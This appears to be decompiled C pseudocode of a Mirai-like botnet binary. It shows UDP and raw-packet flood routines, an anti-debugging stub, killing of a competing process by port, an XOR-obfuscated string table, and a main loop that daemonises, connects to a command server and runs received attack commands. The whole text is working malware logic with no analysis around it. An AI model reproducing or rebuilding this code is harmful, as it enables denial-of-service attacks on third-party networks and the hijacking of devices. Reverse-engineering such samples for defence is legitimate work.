              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar21 + 0x1c) = uVar22;
            }
            if (bVar4 != 0) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar21 + 0x26) = uVar10;
            }
            *(undefined2 *)((int)pvVar21 + 10) = 0;
            uVar10 = checksum_generic(pvVar21,0x14);
            *(undefined2 *)((int)pvVar21 + 10) = uVar10;
            *(undefined2 *)((int)pvVar21 + 0x24) = 0;
            if (iVar17 == 1) {
              uVar10 = checksum_tcpudp(pvVar21,(int)pvVar21 + 0x14,0x1800,0x18);
              *(undefined2 *)((int)pvVar21 + 0x24) = uVar10;
              __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
              __n = 0x2c;
              *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar21 + 0x16);
            }
            else {
              uVar10 = checksum_tcpudp(pvVar21,(int)pvVar21 + 0x14,0x2800,0x28);
              *(undefined2 *)((int)pvVar21 + 0x24) = uVar10;
              __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
              *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar21 + 0x16);
              __n = 0x3c;
            }
            sendto(__fd,pvVar21,__n,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- update_process @ 0000d3a0 ----

void update_process(void)

{
  return;
}

// ---- attack_udp_plain @ 0000d3a4 ----

void attack_udp_plain(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  undefined2 uVar3;
  void *pvVar4;
  void *pvVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  void *pvVar9;
  uint extraout_r2;
  uint uVar10;
  sockaddr *__addr;
  size_t sVar11;
  bool bVar12;
  ushort local_44;
  int local_40;
  int local_3c;
  sockaddr local_38;
  
  pvVar4 = calloc(param_1,4);
  pvVar5 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar1 = attack_get_opt_int(param_3,param_4,1,1);
  bVar12 = (uVar6 & 0xffff) != 0xffff;
  uVar10 = extraout_r2;
  if (bVar12) {
    uVar10 = uVar6 & 0xff;
  }
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  if (bVar12) {
    local_44 = (ushort)(byte)(uVar6 >> 8) | (ushort)(uVar10 << 8);
  }
  else {
    local_44 = rand_next();
  }
  if (param_1 != 0) {
    sVar11 = 0;
    local_40 = 0;
    local_3c = 0;
    do {
      pvVar9 = calloc(0xffff,1);
      *(void **)(local_40 + (int)pvVar4) = pvVar9;
      if (uVar2 == 0xffff) {
        uVar3 = rand_next();
        *(undefined2 *)(param_2 + local_3c + 2) = uVar3;
      }
      else {
        *(ushort *)(param_2 + local_3c + 2) = uVar2 >> 8 | uVar2 << 8;
      }
      __addr = (sockaddr *)(param_2 + local_3c);
      local_3c = local_3c + 0x18;
      iVar8 = socket(2,2,0x11);
      sVar11 = sVar11 + 1;
      *(int *)(local_40 + (int)pvVar5) = iVar8;
      if (iVar8 == -1) {
        return;
      }
      local_38.sa_data[2] = '\0';
      local_38.sa_data[3] = '\0';
      local_38.sa_data[4] = '\0';
      local_38.sa_data[5] = '\0';
      local_38.sa_data._0_2_ = local_44;
      local_38.sa_family = 2;
      bind(iVar8,&local_38,0x10);
      if ((byte)__addr[1].sa_data[2] < 0x20) {
        uVar6._0_2_ = __addr[1].sa_family;
        uVar6._2_1_ = __addr[1].sa_data[0];
        uVar6._3_1_ = __addr[1].sa_data[1];
        uVar10 = rand_next();
        uVar10 = (uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 | uVar6 << 0x18) +
                 (uVar10 >> __addr[1].sa_data[2]);
        *(uint *)(__addr->sa_data + 2) =
             uVar10 >> 0x18 | (uVar10 & 0xff0000) >> 8 | (uVar10 & 0xff00) << 8 | uVar10 * 0x1000000
        ;
      }
      connect(*(int *)(local_40 + (int)pvVar5),__addr,0x10);
      local_40 = local_40 + 4;
    } while (sVar11 != param_1);
  }
  do {
    for (iVar8 = 0; iVar8 < (int)param_1; iVar8 = iVar8 + 1) {
      pvVar9 = *(void **)((int)pvVar4 + iVar8 * 4);
      if (cVar1 != '\0') {
        rand_str(pvVar9,uVar7 & 0xffff);
      }
      send(*(int *)((int)pvVar5 + iVar8 * 4),pvVar9,uVar7 & 0xffff,0x4000);
    }
  } while( true );
}

// ---- attack_method_stdhex @ 0000d620 ----

void attack_method_stdhex(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 *puVar1;
  char cVar2;
  ushort uVar3;
  undefined2 uVar4;
  void *pvVar5;
  void *pvVar6;
  uint uVar7;
  uint uVar8;
  int __fd;
  void *pvVar9;
  uint extraout_r2;
  uint uVar10;
  sockaddr *__addr;
  size_t sVar11;
  int iVar12;
  bool bVar13;
  ushort local_40;
  int local_3c;
  sockaddr local_38;
  
  pvVar5 = calloc(param_1,4);
  pvVar6 = calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0,0x50e);
  cVar2 = attack_get_opt_int(param_3,param_4,1,1);
  bVar13 = (uVar7 & 0xffff) != 0xffff;
  uVar10 = extraout_r2;
  if (bVar13) {
    uVar10 = uVar7 & 0xff;
  }
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  if (bVar13) {
    local_40 = (ushort)(byte)(uVar7 >> 8) | (ushort)(uVar10 << 8);
  }
  else {
    local_40 = rand_next();
  }
  if (param_1 != 0) {
    sVar11 = 0;
    iVar12 = 0;
    local_3c = 0;
    do {
      pvVar9 = calloc(0xffff,1);
      *(void **)(local_3c + (int)pvVar5) = pvVar9;
      if (uVar3 == 0xffff) {
        uVar4 = rand_next();
        *(undefined2 *)(param_2 + iVar12 + 2) = uVar4;
      }
      else {
        *(ushort *)(param_2 + iVar12 + 2) = uVar3 >> 8 | uVar3 << 8;
      }
      __addr = (sockaddr *)(param_2 + iVar12);
      __fd = socket(2,2,0);
      sVar11 = sVar11 + 1;
      iVar12 = iVar12 + 0x18;
      *(int *)(local_3c + (int)pvVar6) = __fd;
      if (__fd == -1) {
        return;
      }
      local_38.sa_data[2] = '\0';
      local_38.sa_data[3] = '\0';
      local_38.sa_data[4] = '\0';
      local_38.sa_data[5] = '\0';
      local_38.sa_data._0_2_ = local_40;
      local_38.sa_family = 2;
      bind(__fd,&local_38,0x10);
      if ((byte)__addr[1].sa_data[2] < 0x20) {
        uVar7._0_2_ = __addr[1].sa_family;
        uVar7._2_1_ = __addr[1].sa_data[0];
        uVar7._3_1_ = __addr[1].sa_data[1];
        uVar10 = rand_next();
        uVar10 = (uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 << 0x18) +
                 (uVar10 >> __addr[1].sa_data[2]);
        *(uint *)(__addr->sa_data + 2) =
             uVar10 >> 0x18 | (uVar10 & 0xff0000) >> 8 | (uVar10 & 0xff00) << 8 | uVar10 * 0x1000000
        ;
      }
      connect(*(int *)(local_3c + (int)pvVar6),__addr,0x10);
      local_3c = local_3c + 4;
    } while (sVar11 != param_1);
  }
  puVar1 = DAT_0000d8c4;
  sVar11 = strlen((char *)*DAT_0000d8c4);
  iVar12 = 0;
  do {
    while ((int)param_1 <= iVar12) {
      iVar12 = 0;
    }
    pvVar9 = *(void **)((int)pvVar5 + iVar12 * 4);
    if (cVar2 != '\0') {
      rand_str(pvVar9,uVar8 & 0xffff);
    }
    send(*(int *)((int)pvVar6 + iVar12 * 4),pvVar9,uVar8 & 0xffff,0x4000);
    send(*(int *)((int)pvVar6 + iVar12 * 4),(void *)*puVar1,sVar11,0x4000);
    iVar12 = iVar12 + 1;
  } while( true );
}

// ---- attack_method_nudp @ 0000d8fc ----

void attack_method_nudp(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  undefined2 uVar2;
  undefined2 uVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  void *pvVar22;
  void *pvVar23;
  uint uVar24;
  void *pvVar25;
  char *__s;
  sockaddr *__addr;
  size_t sVar26;
  bool bVar27;
  int local_90 [4];
  undefined4 local_80;
  int local_7c;
  int local_78;
  undefined4 local_74;
  undefined4 local_70;
  undefined4 local_6c;
  undefined4 local_68;
  undefined4 local_64;
  undefined4 local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  sockaddr local_38;
  
  iVar4 = random_hex();
  iVar5 = random_hex();
  uVar6 = random_hex();
  iVar7 = random_hex();
  iVar8 = random_hex();
  iVar9 = random_hex();
  iVar10 = random_hex();
  iVar11 = random_hex();
  iVar12 = random_hex();
  iVar13 = random_hex();
  iVar14 = random_hex();
  iVar15 = random_hex();
  iVar16 = random_hex();
  iVar17 = random_hex();
  iVar18 = random_hex();
  iVar19 = random_hex();
  iVar20 = random_hex();
  iVar21 = random_hex();
  local_90[1] = iVar5 + iVar4 + DAT_0000dcf4;
  local_90[0] = DAT_0000dcf8;
  local_78 = iVar9 + iVar8 + iVar10 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 + iVar17 +
             iVar18 + iVar19 + iVar20 + iVar21 + DAT_0000dcfc;
  local_90[3] = DAT_0000dd00;
  local_80 = DAT_0000dd04;
  local_74 = DAT_0000dd08;
  local_70 = DAT_0000dd0c;
  local_6c = DAT_0000dd10;
  local_68 = DAT_0000dd14;
  local_64 = DAT_0000dd18;
  local_60 = DAT_0000dd1c;
  local_5c = DAT_0000dd20;
  local_58 = DAT_0000dd24;
  local_54 = DAT_0000dd28;
  local_50 = DAT_0000dd2c;
  local_4c = DAT_0000dd30;
  local_48 = DAT_0000dd34;
  local_44 = DAT_0000dd38;
  local_90[2] = iVar7 + uVar6 + DAT_0000dd3c;
  local_7c = DAT_0000dd3c;
  local_40 = DAT_0000dd40;
  local_3c = DAT_0000dd44;
  pvVar22 = calloc(param_1,4);
  pvVar23 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar24 = attack_get_opt_int(param_3,param_4,6,0xffff);
  attack_get_opt_int(param_3,param_4,0,0x400);
  attack_get_opt_int(param_3,param_4,1,1);
  bVar27 = (uVar24 & 0xffff) != 0xffff;
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  if (bVar27) {
    uVar6 = (uVar24 << 0x10) >> 0x18 | (uVar24 & 0xff) << 8;
  }
  uVar2 = (undefined2)uVar6;
  if (!bVar27) {
    uVar2 = rand_next();
  }
  if (param_1 != 0) {
    sVar26 = 0;
    iVar5 = 0;
    iVar4 = 0;
    do {
      pvVar25 = calloc(0xffff,1);
      *(void **)(iVar5 + (int)pvVar22) = pvVar25;
      if (uVar1 == 0xffff) {
        uVar3 = rand_next();
        *(undefined2 *)(param_2 + iVar4 + 2) = uVar3;
      }
      else {
        *(ushort *)(param_2 + iVar4 + 2) = uVar1 >> 8 | uVar1 << 8;
      }
      __addr = (sockaddr *)(param_2 + iVar4);
      iVar7 = socket(2,2,0);
      sVar26 = sVar26 + 1;
      iVar4 = iVar4 + 0x18;
      *(int *)(iVar5 + (int)pvVar23) = iVar7;
      if (iVar7 == -1) {
        return;
      }
      local_38.sa_data[2] = '\0';
      local_38.sa_data[3] = '\0';
      local_38.sa_data[4] = '\0';
      local_38.sa_data[5] = '\0';
      local_38.sa_data._0_2_ = uVar2;
      local_38.sa_family = 2;
      bind(iVar7,&local_38,0x10);
      if ((byte)__addr[1].sa_data[2] < 0x20) {
        uVar24._0_2_ = __addr[1].sa_family;
        uVar24._2_1_ = __addr[1].sa_data[0];
        uVar24._3_1_ = __addr[1].sa_data[1];
        uVar6 = rand_next();
        uVar6 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 | uVar24 << 0x18
                ) + (uVar6 >> __addr[1].sa_data[2]);
        *(uint *)(__addr->sa_data + 2) =
             uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 | uVar6 * 0x1000000;
      }
      connect(*(int *)(iVar5 + (int)pvVar23),__addr,0x10);
      iVar5 = iVar5 + 4;
    } while (sVar26 != param_1);
  }
  do {
    for (iVar4 = 0; iVar4 < (int)param_1; iVar4 = iVar4 + 1) {
      __s = (char *)local_90[iVar4];
      sVar26 = strlen(__s);
      send(*(int *)((int)pvVar23 + iVar4 * 4),__s,sVar26 + 1,0x4000);
    }
  } while( true );
}

// ---- checksum_generic @ 0000dd48 ----

uint checksum_generic(ushort *param_1,uint param_2)

{
  ushort *puVar1;
  uint uVar2;
  
  if (param_2 < 2) {
    uVar2 = 0;
  }
  else {
    uVar2 = 0;
    puVar1 = param_1;
    do {
      param_2 = param_2 - 2;
      param_1 = puVar1 + 1;
      uVar2 = uVar2 + *puVar1;
      puVar1 = param_1;
    } while (1 < param_2);
  }
  if (param_2 == 1) {
    uVar2 = uVar2 + (byte)*param_1;
  }
  uVar2 = (uVar2 & 0xffff) + (uVar2 >> 0x10);
  return ~(uVar2 + (uVar2 >> 0x10)) & 0xffff;
}

// ---- checksum_tcpudp @ 0000dd98 ----

uint checksum_tcpudp(int param_1,ushort *param_2,int param_3,int param_4)

{
  uint uVar1;
  ushort *puVar2;
  int iVar3;
  
  if (param_4 < 2) {
    iVar3 = 0;
  }
  else {
    iVar3 = 0;
    puVar2 = param_2;
    do {
      param_4 = param_4 + -2;
      param_2 = puVar2 + 1;
      iVar3 = iVar3 + (uint)*puVar2;
      puVar2 = param_2;
    } while (1 < param_4);
  }
  if (param_4 == 1) {
    iVar3 = iVar3 + (uint)(byte)*param_2;
  }
  for (uVar1 = (*(uint *)(param_1 + 0x10) & 0xffff) + (*(uint *)(param_1 + 0xc) & 0xffff) +
               (*(uint *)(param_1 + 0xc) >> 0x10) + (*(uint *)(param_1 + 0x10) >> 0x10) + param_3 +
               iVar3 + (uint)*(byte *)(param_1 + 9) * 0x100; uVar1 >> 0x10 != 0;
      uVar1 = (uVar1 & 0xffff) + (uVar1 >> 0x10)) {
  }
  return ~uVar1 & 0xffff;
}

// ---- anti_gdb_entry @ 0000e080 ----

void anti_gdb_entry(void)

{
  *DAT_0000e094 = DAT_0000e090;
  return;
}

// ---- teardown_connection @ 0000e098 ----

void teardown_connection(void)

{
  int *piVar1;
  
  piVar1 = DAT_0000e0c4;
  if (*DAT_0000e0c4 != -1) {
    close(*DAT_0000e0c4);
  }
  *piVar1 = -1;
  sleep(1);
  return;
}

// ---- ensure_single_instance @ 0000e0c8 ----

void ensure_single_instance(void)

{
  int *piVar1;
  char *pcVar2;
  int iVar3;
  uint uVar4;
  int *piVar5;
  sockaddr local_2c;
  undefined4 local_1c;
  
  local_1c = 1;
  iVar3 = socket(2,1,0);
  piVar1 = DAT_0000e21c;
  *DAT_0000e21c = iVar3;
  if (iVar3 != -1) {
    setsockopt(iVar3,1,2,&local_1c,4);
    iVar3 = *piVar1;
    uVar4 = fcntl(iVar3,3,0);
    fcntl(iVar3,4,uVar4 | 0x800);
    pcVar2 = DAT_0000e220;
    if (*DAT_0000e220 == '\0') {
      local_2c.sa_data._2_4_ = *(undefined4 *)DAT_0000e224;
    }
    else {
      local_2c.sa_data[2] = '\x7f';
      local_2c.sa_data[3] = '\0';
      local_2c.sa_data[4] = '\0';
      local_2c.sa_data[5] = '\x01';
    }
    local_2c.sa_data[0] = -0x4c;
    local_2c.sa_data[1] = 'M';
    piVar5 = __GI___errno_location();
    *piVar5 = 0;
    local_2c.sa_family = 2;
    iVar3 = bind(*piVar1,&local_2c,0x10);
    if (iVar3 == -1) {
      if ((*piVar5 == 99) && (*pcVar2 != '\0')) {
        *DAT_0000e220 = '\0';
      }
      local_2c.sa_data[2] = '\0';
      local_2c.sa_data[3] = '\0';
      local_2c.sa_data[4] = '\0';
      local_2c.sa_data[5] = '\0';
      local_2c.sa_family = 2;
      local_2c.sa_data[0] = -0x4c;
      local_2c.sa_data[1] = 'M';
      connect(*piVar1,&local_2c,0x10);
      sleep(5);
      close(*piVar1);
      killer_kill_by_port(0x4db4);
      ensure_single_instance();
    }
    else {
      listen(*DAT_0000e21c,1);
    }
  }
  return;
}

// ---- main @ 0000e228 ----

undefined4 main(int param_1,undefined4 *param_2)

{
  sockaddr *psVar1;
  undefined4 *puVar2;
  uint *puVar3;
  undefined1 uVar4;
  undefined4 uVar5;
  int iVar6;
  int iVar7;
  void *__buf;
  __pid_t _Var8;
  uint uVar9;
  int *piVar10;
  ssize_t sVar11;
  uint uVar12;
  int extraout_r1;
  undefined4 uVar13;
  int local_59c;
  undefined1 auStack_598 [1024];
  fd_set local_198;
  fd_set local_118;
  undefined1 auStack_98 [32];
  undefined1 auStack_78 [32];
  sockaddr sStack_58;
  timeval local_48;
  timeval tStack_40;
  socklen_t local_38;
  socklen_t local_34;
  size_t local_30;
  ushort local_2a [3];
  
  local_30 = 0;
  sigemptyset((sigset_t *)&tStack_40);
  sigaddset((sigset_t *)&tStack_40,2);
  sigprocmask(0,(sigset_t *)&tStack_40,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,DAT_0000e908);
  uVar5 = util_local_addr();
  psVar1 = DAT_0000e90c;
  *(undefined4 *)(DAT_0000e90c->sa_data + 2) = DAT_0000e910;
  puVar2 = DAT_0000e914;
  psVar1->sa_data[0] = '\0';
  psVar1->sa_data[1] = '\x17';
  psVar1->sa_family = 2;
  *puVar2 = uVar5;
  table_init();
  anti_gdb_entry(0);
  ensure_single_instance();
  rand_init();
  util_zero(auStack_98,0x20);
  if ((param_1 == 2) && (iVar6 = util_strlen(param_2[1]), iVar6 < 0x20)) {
    util_strcpy(auStack_98,param_2[1]);
    uVar13 = param_2[1];
    uVar5 = util_strlen(uVar13);
    util_zero(uVar13,uVar5);
  }
  util_strcpy(*param_2,DAT_0000e918);
  uVar5 = rand_next();
  iVar6 = util_strlen(*param_2);
  iVar7 = util_strlen(*param_2);
  __aeabi_uidivmod(uVar5,0x14 - iVar6);
  rand_alphastr(auStack_78,iVar7 + extraout_r1);
  auStack_78[iVar7 + extraout_r1] = 0;
  prctl(0xf,DAT_0000e91c);
  table_unlock_val(2);
  __buf = (void *)table_retrieve_val(2,&local_30);
  write(1,__buf,local_30);
  write(1,DAT_0000e920,1);
  table_lock_val(2);
  _Var8 = fork();
  if (0 < _Var8) {
    return 0;
  }
  _Var8 = setsid();
  close(0);
  close(1);
  close(2);
  attack_init();
  killer_init();
  local_59c = 0;
LAB_0000e40c:
  while( true ) {
    do {
      puVar3 = DAT_0000e928;
      local_118.fds_bits[0] = 0;
      iVar6 = 4;
      do {
        iVar7 = iVar6;
        *(undefined4 *)((int)local_118.fds_bits + iVar7) = 0;
        iVar6 = iVar7 + 4;
      } while (iVar7 + 4 != 0x80);
      local_198.fds_bits[0] = 0;
      iVar7 = iVar7 + -0x78;
      do {
        *(undefined4 *)((int)local_198.fds_bits + iVar7) = 0;
        iVar7 = iVar7 + 4;
      } while (iVar7 != 0x80);
      uVar9 = *DAT_0000e924;
      if (uVar9 != 0xffffffff) {
        local_118.fds_bits[uVar9 >> 5] = local_118.fds_bits[uVar9 >> 5] | 1 << (uVar9 & 0x1f);
      }
      if (*DAT_0000e928 == 0xffffffff) {
        uVar9 = socket(2,1,0);
        *puVar3 = uVar9;
        if (uVar9 != 0xffffffff) {
          uVar12 = fcntl(uVar9,3,0);
          fcntl(uVar9,4,uVar12 | 0x800);
          if ((code *)*DAT_0000e938 != (code *)0x0) {
            (*(code *)*DAT_0000e938)();
          }
          psVar1 = DAT_0000e90c;
          uVar9 = *puVar3;
          *DAT_0000e92c = '\x01';
          connect(uVar9,psVar1,0x10);
        }
      }
      if (*DAT_0000e92c == '\0') {
        uVar9 = *DAT_0000e928;
        local_118.fds_bits[uVar9 >> 5] = local_118.fds_bits[uVar9 >> 5] | 1 << (uVar9 & 0x1f);
      }
      else {
        uVar9 = *DAT_0000e928;
        local_198.fds_bits[uVar9 >> 5] = local_198.fds_bits[uVar9 >> 5] | 1 << (uVar9 & 0x1f);
      }
      if ((int)uVar9 < (int)*DAT_0000e924) {
        uVar9 = *DAT_0000e924;
      }
      local_48.tv_sec = 10;
      local_48.tv_usec = 0;
      iVar6 = select(uVar9 + 1,&local_118,&local_198,(fd_set *)0x0,&local_48);
    } while (iVar6 == -1);
    if (iVar6 == 0) {
      iVar6 = local_59c +
              ((int)((ulonglong)((longlong)DAT_0000e930 * (longlong)local_59c) >> 0x20) -
              (local_59c >> 0x1f)) * -6;
      local_59c = local_59c + 1;
      local_2a[0] = 0;
      if (iVar6 == 0) {
        send(*DAT_0000e928,local_2a,2,0x4000);
      }
    }
    puVar3 = DAT_0000e928;
    uVar9 = *DAT_0000e924;
    if ((uVar9 != 0xffffffff) && ((local_118.fds_bits[uVar9 >> 5] >> (uVar9 & 0x1f) & 1U) != 0)) {
      local_34 = 0x10;
      accept(uVar9,&sStack_58,&local_34);
      killer_kill();
      attack_kill_all();
      kill(-_Var8,9);
      exit(0);
    }
    if (*DAT_0000e92c == '\0') goto LAB_0000e670;
    uVar9 = *DAT_0000e928;
    iVar6 = local_198.fds_bits[uVar9 >> 5];
    *DAT_0000e92c = '\0';
    puVar3 = DAT_0000e928;
    if ((iVar6 >> (uVar9 & 0x1f) & 1U) == 0) break;
    local_34 = 0;
    local_38 = 4;
    getsockopt(uVar9,1,4,&local_34,&local_38);
    if (local_34 == 0) {
      uVar4 = util_strlen(auStack_98);
      local_2a[0] = CONCAT11(local_2a[0]._1_1_,uVar4);
      uVar5 = util_local_addr();
      *puVar2 = uVar5;
      send(*puVar3,DAT_0000e93c,4,0x4000);
      send(*puVar3,local_2a,1,0x4000);
      if ((byte)local_2a[0] != 0) {
        send(*puVar3,auStack_98,(uint)(byte)local_2a[0],0x4000);
      }
    }
    else {
      close(*puVar3);
      *puVar3 = 0xffffffff;
      uVar9 = rand_next();
      sleep(uVar9 + (uint)((ulonglong)uVar9 * (ulonglong)DAT_0000e934 >> 0x23) * -10 + 1);
    }
  }
  goto LAB_0000e71c;
LAB_0000e670:
  uVar9 = *DAT_0000e928;
  if ((uVar9 == 0xffffffff) || ((local_118.fds_bits[uVar9 >> 5] >> (uVar9 & 0x1f) & 1U) == 0))
  goto LAB_0000e40c;
  local_2a[0] = 0;
  piVar10 = __GI___errno_location();
  *piVar10 = 0;
  sVar11 = recv(*puVar3,local_2a,2,0x4002);
  if (sVar11 != -1) {
    if (sVar11 == 0) goto LAB_0000e71c;
    if (local_2a[0] == 0) {
      recv(*puVar3,local_2a,2,0x4000);
      goto LAB_0000e40c;
    }
    uVar9 = (uint)(local_2a[0] >> 8) | (local_2a[0] & 0xff) << 8;
    local_2a[0] = (ushort)uVar9;
    if (0x400 < uVar9) {
      close(*puVar3);
      *puVar3 = 0xffffffff;
      goto LAB_0000e40c;
    }
    *piVar10 = 0;
    sVar11 = recv(*puVar3,auStack_598,uVar9,0x4002);
    if (sVar11 != -1) {
      if (sVar11 != 0) {
        recv(*puVar3,local_2a,2,0x4000);
        uVar9 = (uint)(local_2a[0] >> 8) | (local_2a[0] & 0xff) << 8;
        local_2a[0] = (ushort)uVar9;
        recv(*puVar3,auStack_598,uVar9,0x4000);
        if (local_2a[0] != 0) {
          attack_parse(auStack_598);
        }
        goto LAB_0000e40c;
      }
      goto LAB_0000e71c;
    }
  }
  if (*piVar10 == 4 || *piVar10 == 0xb) goto LAB_0000e40c;
LAB_0000e71c:
  teardown_connection();
  goto LAB_0000e40c;
}

// ---- table_retrieve_val @ 0000f0cc ----

undefined4 table_retrieve_val(int param_1,uint *param_2)

{
  undefined4 uVar1;
  uint uVar2;
  
  uVar2 = param_1 * 8 + DAT_0000f0ec;
  if (param_2 != (uint *)0x0) {
    uVar2 = (uint)*(ushort *)(uVar2 + 4);
  }
  uVar1 = *(undefined4 *)(param_1 * 8 + DAT_0000f0ec);
  if (param_2 != (uint *)0x0) {
    *param_2 = uVar2;
  }
  return uVar1;
}

// ---- table_lock_val @ 0000f190 ----

void table_lock_val(int param_1)

{
  int *piVar1;
  undefined4 uVar2;
  int iVar3;
  
  piVar1 = (int *)(param_1 * 8 + DAT_0000f188);
  uVar2 = *DAT_0000f18c;
  if ((short)piVar1[1] != 0) {
    iVar3 = 0;
    do {
      *(byte *)(iVar3 + *piVar1) = (byte)uVar2 ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 8) ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 0x10) ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 0x18) ^ *(byte *)(iVar3 + *piVar1);
      iVar3 = iVar3 + 1;
    } while (iVar3 < (int)(uint)*(ushort *)(piVar1 + 1));
  }
  return;
}

// ---- table_unlock_val @ 0000f194 ----

void table_unlock_val(int param_1)

{
  int *piVar1;
  undefined4 uVar2;
  int iVar3;
  
  piVar1 = (int *)(param_1 * 8 + DAT_0000f188);
  uVar2 = *DAT_0000f18c;
  if ((short)piVar1[1] != 0) {
    iVar3 = 0;
    do {
      *(byte *)(iVar3 + *piVar1) = (byte)uVar2 ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 8) ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 0x10) ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 0x18) ^ *(byte *)(iVar3 + *piVar1);
      iVar3 = iVar3 + 1;
    } while (iVar3 < (int)(uint)*(ushort *)(piVar1 + 1));
  }
  return;
}

// ---- add_entry @ 0000f198 ----

void add_entry(int param_1,undefined4 param_2,size_t param_3)

{
  int iVar1;
  void *pvVar2;
  
  pvVar2 = malloc(param_3);
  util_memcpy(pvVar2,param_2,param_3);
  iVar1 = DAT_0000f1e4;
  *(short *)(param_1 * 8 + DAT_0000f1e4 + 4) = (short)param_3;
  *(void **)(iVar1 + param_1 * 8) = pvVar2;
  return;
}

// ---- table_init @ 0000f1e8 ----

void table_init(void)

{
  add_entry(1,DAT_0000f258,0x18);
  add_entry(2,DAT_0000f25c,0x24);
  add_entry(3,DAT_0000f260,7);
  add_entry(4,DAT_0000f264,5);
  add_entry(5,DAT_0000f268,4);
  add_entry(6,DAT_0000f26c,9);
  return;
}

// ---- util_strlen @ 0000f7d8 ----

void util_strlen(char *param_1)

{
  int iVar1;
  
  if (*param_1 == '\0') {
    return;
  }
  iVar1 = 0;
  do {
    iVar1 = iVar1 + 1;
  } while (param_1[iVar1] != '\0');
  return;
}

// ---- util_strcat @ 0000f800 ----

void util_strcat(char *param_1,char *param_2)

{
  char cVar1;
  
  cVar1 = *param_1;
  while (cVar1 != '\0') {
    param_1 = param_1 + 1;
    cVar1 = *param_1;
  }
  cVar1 = *param_2;
  if (cVar1 != '\0') {
    do {
      *param_1 = cVar1;
      param_2 = param_2 + 1;
      cVar1 = *param_2;
      param_1 = param_1 + 1;
    } while (cVar1 != '\0');
    return;
  }
  return;
}

// ---- util_memcpy @ 0000f838 ----

void util_memcpy(int param_1,int param_2,int param_3)

{
  int iVar1;
  
  if (param_3 == 0) {
    return;
  }
  iVar1 = 0;
  do {
    *(undefined1 *)(iVar1 + param_1) = *(undefined1 *)(iVar1 + param_2);
    iVar1 = iVar1 + 1;
  } while (iVar1 != param_3);
  return;
}

